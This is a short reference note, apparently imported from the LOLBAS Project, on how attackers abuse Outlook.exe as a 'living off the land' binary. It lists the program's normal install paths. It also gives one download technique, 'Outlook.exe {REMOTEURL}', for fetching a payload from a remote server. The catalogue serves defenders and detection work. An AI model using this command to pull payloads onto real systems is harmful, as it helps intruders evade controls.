---
title: "Outlook.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# Outlook.exe

Microsoft Office component

## How attackers use it
- **Download** (T1105): Downloads payload from remote server
  `Outlook.exe {REMOTEURL}`

## Normal locations
- `C:\Program Files (x86)\Microsoft Office 16\ClientX86\Root\Office16\Outlook.exe`
- `C:\Program Files\Microsoft Office 16\ClientX64\Root\Office16\Outlook.exe`
- `C:\Program Files (x86)\Microsoft Office\Office16\Outlook.exe`
- `C:\Program Files\Microsoft Office\Office16\Outlook.exe`
- `C:\Program Files (x86)\Microsoft Office 15\ClientX86\Root\Office15\Outlook.exe`
- `C:\Program Files\Microsoft Office 15\ClientX64\Root\Office15\Outlook.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
